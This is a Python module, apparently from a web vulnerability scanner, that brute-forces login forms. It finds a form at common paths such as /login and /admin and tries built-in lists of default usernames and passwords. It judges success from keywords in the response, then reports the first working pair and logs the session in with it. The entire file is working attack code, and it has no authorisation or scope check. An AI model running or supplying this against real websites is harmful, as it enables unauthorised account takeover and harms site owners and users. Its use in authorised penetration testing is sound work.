import requests
from bs4 import BeautifulSoup
from rich.console import Console
from rich.panel import Panel

console = Console()

# Common username and password lists
COMMON_USERNAMES = [
    "admin", "administrator", "root", "user", "test",
    "guest", "manager", "support", "info", "webmaster",
    "superuser", "sysadmin", "operator", "moderator", "demo",
]

COMMON_PASSWORDS = [
    "admin", "password", "123456", "password123", "admin123",
    "root", "toor", "test", "guest", "12345678",
    "qwerty", "letmein", "welcome", "monkey", "dragon",
    "master", "pass", "1234", "abc123", "111111",
]

def find_login_form(session, url):
    try:
        resp = session.get(url, timeout=10)
        soup = BeautifulSoup(resp.text, "html.parser")

        for form in soup.find_all("form"):
            inputs     = form.find_all("input")
            has_user   = False
            has_pass   = False
            user_field = ""
            pass_field = ""
            hidden     = {}
            action     = form.get("action", url)
            method     = form.get("method", "post").upper()

            for inp in inputs:
                itype = inp.get("type", "text").lower()
                iname = inp.get("name", "")
                ival  = inp.get("value", "")

                if itype in ("text", "email") and iname:
                    has_user   = True
                    user_field = iname
                elif itype == "password" and iname:
                    has_pass   = True
                    pass_field = iname
                elif itype == "hidden" and iname:
                    hidden[iname] = ival

            if has_user and has_pass:
                return {
                    "action":     action if action.startswith("http") else url,
                    "method":     method,
                    "user_field": user_field,
                    "pass_field": pass_field,
                    "hidden":     hidden
                }
    except Exception as e:
        console.print("[yellow]  Brute force warning: " + str(e) + "[/yellow]")
    return None

def try_login(session, form_info, username, password):
    try:
        data = dict(form_info["hidden"])
        data[form_info["user_field"]] = username
        data[form_info["pass_field"]] = password

        if form_info["method"] == "POST":
            resp = session.post(form_info["action"], data=data, timeout=10, allow_redirects=True)
        else:
            resp = session.get(form_info["action"],  params=data, timeout=10, allow_redirects=True)

        body = resp.text.lower()

        # Success signals
        success_signals = [
            "logout", "dashboard", "welcome", "profile",
            "sign out", "log out", "my account", "home"
        ]
        # Fail signals
        fail_signals = [
            "invalid", "incorrect", "wrong", "failed",
            "error", "try again", "bad credentials"
        ]

        has_success = any(s in body for s in success_signals)
        has_fail    = any(s in body for s in fail_signals)

        if has_success and not has_fail:
            return True
        return False

    except Exception:
        return False

def run_brute_force(target, session, login_url=""):
    console.print("\n[cyan]  Starting login brute force...[/cyan]")
    findings = []

    # Determine login URL
    if login_url:
        urls_to_try = [login_url if login_url.startswith("http") else target.rstrip("/") + "/" + login_url.lstrip("/")]
    else:
        urls_to_try = [
            target.rstrip("/") + "/login",
            target.rstrip("/") + "/signin",
            target.rstrip("/") + "/admin",
            target.rstrip("/") + "/admin/login",
            target.rstrip("/") + "/user/login",
        ]

    form_info = None
    form_url  = ""

    for url in urls_to_try:
        form_info = find_login_form(session, url)
        if form_info:
            form_url = url
            console.print("[green]  Found login form at: " + url + "[/green]")
            break

    if not form_info:
        console.print("[yellow]  No login form found for brute force[/yellow]")
        return findings

    console.print("[cyan]  Testing " + str(len(COMMON_USERNAMES)) + " usernames x " + str(len(COMMON_PASSWORDS)) + " passwords...[/cyan]")

    for username in COMMON_USERNAMES:
        for password in COMMON_PASSWORDS:
            success = try_login(session, form_info, username, password)
            if success:
                finding = {
                    "vuln_type":  "brute_force",
                    "url":        form_url,
                    "input":      form_info["user_field"],
                    "payload":    username + ":" + password,
                    "confidence": "high",
                    "evidence":   "Valid credentials found — login successful with " + username + ":" + password,
                    "response":   ""
                }
                findings.append(finding)
                console.print(Panel(
                    "[red]FOUND: BRUTE FORCE SUCCESS[/red]\n"
                    "URL:        " + form_url + "\n"
                    "Username:   [bold]" + username + "[/bold]\n"
                    "Password:   [bold]" + password + "[/bold]\n"
                    "Confidence: high\n"
                    "Evidence:   Valid credentials confirmed",
                    border_style="red",
                    width=70
                ))
                # Update session with found credentials
                try_login(session, form_info, username, password)
                return findings  # Stop after first valid credentials found

    if not findings:
        console.print("[yellow]  Brute force: no valid credentials found[/yellow]")

    return findings
